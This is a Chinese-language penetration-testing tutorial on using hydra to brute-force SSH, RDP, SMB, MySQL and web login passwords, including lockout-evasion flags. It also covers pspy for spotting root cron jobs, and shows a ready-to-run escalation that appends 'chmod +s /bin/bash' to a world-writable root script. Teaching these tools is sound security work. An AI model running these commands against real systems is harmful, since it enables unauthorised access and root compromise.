---
title: "hydra 与 pspy：口令爆破与进程监控"
date: 2025-08-05
categories: [知识仓库,工具使用]
tags: [hydra,爆破,弱口令,pspy,提权,进程监控,提权链]
---

这两个工具放在一起写，是因为它们在实战里前后衔接：hydra 负责从外面打进内网（爆破 SSH/FTP/MySQL 这类服务的口令），pspy 负责打进去之后找提权点（盯住系统里以 root 运行的定时任务）。一个向外打，一个向内看。

### **<span style="color:#3498db">参数速查</span>**

下面按工具把本篇用到的参数列一遍，后面看到命令时可以直接回来对照。

**hydra**

| 参数 | 说明 |
| --- | --- |
| `-l` | 指定单个用户名 |
| `-L` | 指定用户名字典 |
| `-p` | 指定单个密码 |
| `-P` | 指定密码字典 |
| `-t` | 每个目标的并发任务数 |
| `-V` | 把每次尝试的用户名和密码都打印出来 |
| `-W` | 每次尝试后等待的秒数，用于规避账号锁定 |
| `-f` | 找到第一组有效凭据后立即停止 |
| `-s` | 指定服务端口，服务不在默认端口时使用 |
| `http-post-form` | Web 表单爆破模式，格式为 `路径:POST体:失败标志` |
| `^USER^` / `^PASS^` | POST 体里的用户名 / 密码占位符 |
| `F=` | 失败标志，写失败页面独有的字符串 |
| `S=` | 成功标志，写成功页面独有的字符串 |

**pspy**

| 参数 | 说明 |
| --- | --- |
| `-p` | 输出进程事件，默认开启 |
| `-f` | 输出文件系统事件，默认关闭 |
| `-pf` | 进程和文件系统事件同时输出 |
| `-i` | procfs 扫描间隔，单位毫秒 |
| `-r` | 递归监听的目录，可重复指定多个 |
| `-d` | 非递归监听的目录，可重复指定多个 |

### **<span style="color:#3498db">一、hydra 爆破服务口令</span>**

**基本用法**是 `hydra -l 用户名 -P 密码字典 目标 服务`：

```bash
hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://192.168.1.10
```
{: .nolineno }

```text
Hydra v9.5 (c) 2023 by van Hauser/THC & David Maciejak

[DATA] max 16 tasks per 1 server, overall 16 tasks, 14344399 login tries (l:1/p:14344399), ~896524 tries per task
[DATA] attacking ssh://192.168.1.10:22/
[22][ssh] host: 192.168.1.10   login: root   password: toor
[STATUS] attack finished for 192.168.1.10 (valid pair found)
1 of 1 target successfully completed, 1 valid password found
```
{: .nolineno }

关键就那一行 `[22][ssh] host: ... login: ... password: ...`，格式固定：

- `[22][ssh]`：端口和协议；
- `host`：目标地址；
- `login`：命中的用户名；
- `password`：命中的口令。

最后一行是统计结果，`1 valid password found` 说明这次跑通了。看到 `valid pair found` 后会立刻停下，不会继续把剩下的字典跑完。

`rockyou.txt` 有一千四百万条，全量跑 SSH 基本不现实——SSH 每次认证都要做密钥交换，一次尝试就是几百毫秒，加上服务端可能有失败次数限制，跑到一半就被封了。所以实际用法都是**小字典 + 精准用户名**。

**用户名和密码都用字典**（也叫撞库）：

```bash
hydra -L users.txt -P pass.txt ssh://192.168.1.10 -t 4 -V
```
{: .nolineno }

```text
[DATA] max 4 tasks per 1 server, overall 4 tasks, 120 login tries (l:6/p:20), ~30 tries per task
[ATTEMPT] target 192.168.1.10 - login "admin" - pass "123456" - 1 of 120
[ATTEMPT] target 192.168.1.10 - login "admin" - pass "admin888" - 2 of 120
[22][ssh] host: 192.168.1.10   login: admin   password: Admin@123
[STATUS] attack finished for 192.168.1.10 (valid pair found)
```
{: .nolineno }

`-L` 是用户名字典、`-P` 是密码字典，小写 `-l` / `-p` 则是指定单个值。`-V` 把每次尝试都打印出来（`[ATTEMPT]`），`-t 4` 限制并发为 4。并发不是越高越好，SSH 默认 `MaxStartups` 是 10，打太高会直接被服务器拒绝连接，表现是大量 `error: could not connect`。

**常见服务的写法**：

```bash
# FTP
hydra -l admin -P pass.txt ftp://192.168.1.10

# MySQL（注意协议前缀和 -s 指定端口）
hydra -l root -P pass.txt mysql://192.168.1.10

# RDP (Windows 远程桌面)
hydra -l administrator -P pass.txt rdp://192.168.1.20

# SMB
hydra -l administrator -P pass.txt smb://192.168.1.20

# HTTP 表单登录（配合 Burp 抓到的请求）
hydra -l admin -P pass.txt 192.168.1.10 http-post-form \
  "/login.php:username=^USER^&password=^PASS^:F=用户名或密码错误"
```
{: .nolineno }

最后那条是 Web 登录爆破，格式是 `路径:POST体:失败标志`。`^USER^` 和 `^PASS^` 是占位符，`F=` 后面跟失败页面的特征字符串。**这一步最容易配错**：如果失败标志写错（比如挑了一个成功页面也有的词），hydra 会把所有失败都当成成功，出来一堆误报。所以正确做法是先用 Burp 手动发一次错误口令，记下响应里独有的那句话，再填进 `F=`。

另一种写法是 `S=`，指定成功标志：

```bash
hydra -l admin -P pass.txt 192.168.1.10 http-post-form \
  "/login.php:username=^USER^&password=^PASS^:S=Location: /dashboard"
```
{: .nolineno }

`F=` 和 `S=` 二选一，用哪个取决于响应更容易区分。响应里有跳转的，用 `S=` 更可靠。

**控制速度和规避锁定**：

```bash
hydra -l admin -P pass.txt ssh://192.168.1.10 -t 2 -W 3 -f
```
{: .nolineno }

`-t 2` 并发降到 2，`-W 3` 每次尝试后等 3 秒，`-f` 一旦命中最先找到的那组就停止。这三个参数针对的是**账号锁定策略**——很多系统连续失败 5 次就锁 15 分钟，这时候并发打就是自找，不如慢慢来。

### **<span style="color:#3498db">二、hydra 的使用前提</span>**

爆破能不能成功，取决于三件事，跟工具本身关系不大：

1. **有没有弱口令**。`admin/admin`、`root/toor`、`test/123456` 这类组合在老系统和测试环境里命中率很高，生产系统上配了强密码策略的基本没戏；
2. **有没有防护**。失败次数限制、验证码、账户锁定、IP 封禁，任意一个都能让爆破失效；
3. **字典合不合适**。针对企业环境，用 `seclists` 里的 `Passwords/` 系列比 `rockyou` 更有效，因为后者是多年前的泄露库，很多现代密码策略都不允许。

所以实战里 hydra 更多是"验证弱口令"而不是"暴力破解"，先拿小字典试一批常见组合，跑不通就该换思路，别死磕。

### **<span style="color:#3498db">三、pspy 监控进程</span>**

拿到一个低权限 shell 之后，提权最常见的方向是找"以 root 身份运行的定时任务"。`crontab -l` 只能看当前用户的任务，`/etc/crontab` 一般没有读权限，`systemctl list-timers` 也可能被限制。pspy 的做法是绕过这些限制，直接从 `/proc` 里抓进程。

**它的原理**：不需要 root 也能读 `/proc` 下的进程信息，但轮询太快占 CPU、太慢会漏掉短命进程。pspy 用 inotify 监听 `/usr`、`/tmp`、`/etc`、`/home`、`/var`、`/opt` 这些目录，一旦有文件变动（进程启动往往伴随文件访问）就立刻去扫一遍 `/proc`，从而在不提权的情况下抓到大部分短时进程。

**直接上传运行**：

```bash
# 传到目标上，给执行权限，跑起来
chmod +x pspy64
./pspy64
```
{: .nolineno }

```text
pspy - version: v1.2.1 - Commit SHA: 0f5fbd0

     ██▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓
     ▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓
     ...

Config: Printing events (proc+fs): proc=false, fs=false
Inotify watcher limit: 524288 (/proc/sys/fs/inotify/max_user_watches)
Inotify watchers set up: Watching 29547 directories - watching now

2025/08/05 09:01:01 CMD: UID=0    PID=1204   | /usr/sbin/CRON -f
2025/08/05 09:01:01 CMD: UID=0    PID=1205   | /bin/sh -c /opt/backup/backup.sh
2025/08/05 09:01:01 CMD: UID=0    PID=1206   | /bin/bash /opt/backup/backup.sh
2025/08/05 09:01:01 CMD: UID=0    PID=1207   | /usr/bin/tar -czf /var/backups/site.tar.gz /var/www/html
2025/08/05 09:02:01 CMD: UID=0    PID=1215   | /bin/sh -c /usr/local/bin/reset_pw.sh
2025/08/05 09:02:01 CMD: UID=0    PID=1216   | /usr/bin/python3 /usr/local/bin/reset_pw.sh
2025/08/05 09:05:12 CMD: UID=33   PID=1223   | /usr/sbin/apache2 -k start
2025/08/05 09:07:44 CMD: UID=1001 PID=1230   | /bin/sh -c echo "dGVzdA==" >> /tmp/cache.tmp
```
{: .nolineno }

每一行的结构是 **`时间 CMD: UID=... PID=... | 完整命令行`**，这是最有价值的部分——它把进程的完整启动命令显示出来了，包括参数。

从上面这段输出能直接读出几条信息：

- `UID=0 PID=1205 /bin/sh -c /opt/backup/backup.sh`：**root 权限执行 `/opt/backup/backup.sh`**，每分钟一次（09:01:01，再看下一分钟还出现就是定时任务）；
- `UID=0 PID=1216 /usr/bin/python3 /usr/local/bin/reset_pw.sh`：另一个 root 脚本，每分钟执行；
- `UID=1001 ... echo "dGVzdA==" >> /tmp/cache.tmp`：普通用户往 `/tmp` 写文件，如果这个文件之后被 root 读取或执行，就是文件竞争提权点。

重点看 `UID=0` 的行。发现 root 定时任务后，下一步就是看这个脚本文件能不能改：

```bash
ls -l /opt/backup/backup.sh
```
{: .nolineno }

```text
-rwxrwxrwx 1 root root 184 Aug  1 11:20 /opt/backup/backup.sh
```
{: .nolineno }

权限 `rwxrwxrwx` 意味着**任何人都能写**。把命令追加进去：

```bash
echo 'chmod +s /bin/bash' >> /opt/backup/backup.sh
```
{: .nolineno }

等下一分钟 cron 以 root 身份执行这个脚本，`/bin/bash` 就被加了 SUID 位，之后直接 `bash -p` 就是 root。这就是从 pspy 的发现到提权完成的完整链路。

### **<span style="color:#3498db">四、pspy 的常用参数</span>**

```bash
# 同时看进程和文件系统事件，扫描间隔 1 秒
./pspy64 -pf -i 1000

# 只看 root 进程
./pspy64 | grep "UID=0"

# 缩小监听范围，减少目录数量和噪音
./pspy64 -r /opt -r /usr/local -d /etc

# 输出存文件，后台跑，不容易断
./pspy64 -pf > /tmp/pspy.log 2>&1 &
```
{: .nolineno }

`-p` 打印进程事件（默认开），`-f` 打印文件系统事件（默认关），`-i` 是 procfs 扫描间隔毫秒数，`-r` 递归监听目录，`-d` 非递归监听。`-r`/`-d` 可以重复写多个，缩小范围能显著减少 inotify 的目录数量和输出噪音。

输出里还会出现 `UID=???` 的行，这通常是因为进程权限不足以读该进程的 `/proc/<pid>`，属正常现象，不用管。

### **<span style="color:#3498db">五、两个工具的衔接</span>**

一次完整的内网横向大概是这样：

1. **nmap 扫出开放端口**，发现 22 开着；
2. **hydra 小字典验证弱口令**，拿到 `admin/Admin@123`；
3. **登录后上传 pspy**，跑几分钟等定时任务触发；
4. **pspy 发现 root 脚本**，检查文件权限；
5. **改脚本或利用竞争条件提权**。

前三步是选型的活，第四步是判读的活，第五步才是利用。pspy 的价值在于把"系统里到底在跑什么"这件事从黑盒变成可观测，很多时候提权就差这一眼。

### **<span style="color:#3498db">注意</span>**

hydra 的爆破痕迹非常明显，系统日志里会留下成片的失败记录，有的还会触发账户锁定把正常用户挡在外面。pspy 本身是只读的，但**修改脚本提权属于写入操作**，会破坏系统原有状态，在真实业务系统上可能导致备份失败、服务中断。

另外 pspy 只能看到在自己运行之后启动的进程，定时任务周期长的话要跑够时间。为了覆盖率，通常挂后台跑十几分钟，期间做别的事，再回来翻日志——光跑十秒看看输出，很容易一条 root 任务都碰不上。
